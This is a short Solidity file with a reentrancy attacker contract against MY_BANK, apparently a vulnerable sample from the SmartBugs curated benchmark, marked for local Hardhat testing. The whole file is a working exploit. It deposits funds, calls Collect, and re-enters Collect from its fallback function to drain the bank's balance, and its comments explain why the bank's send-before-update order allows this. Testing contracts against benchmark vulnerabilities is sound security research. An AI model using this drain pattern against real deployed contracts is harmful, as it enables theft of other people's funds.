/*
 * Reentrancy attacker for MY_BANK (SmartBugs curated sample)
 * Local Hardhat test only.
 */
pragma solidity ^0.4.25;

contract MY_BANK_I {
    function Put(uint _unlockTime) public payable;
    function Collect(uint _am) public payable;
}

contract Attacker {
    MY_BANK_I public bank;
    uint public amount;

    constructor(address _bank) public {
        bank = MY_BANK_I(_bank);
    }

    // Deposit our own funds so acc.balance >= MinSum and unlockTime == now.
    function deposit() public payable {
        amount = msg.value;
        bank.Put.value(msg.value)(0);
    }

    // Kick off the drain. The bank uses msg.sender.call.value(_am)() before
    // decrementing our balance, so our fallback can re-enter Collect.
    function attack() public {
        bank.Collect(amount);
    }

    // Re-enter while the bank still holds at least `amount`.
    function () public payable {
        if (address(bank).balance >= amount) {
            bank.Collect(amount);
        }
    }
}
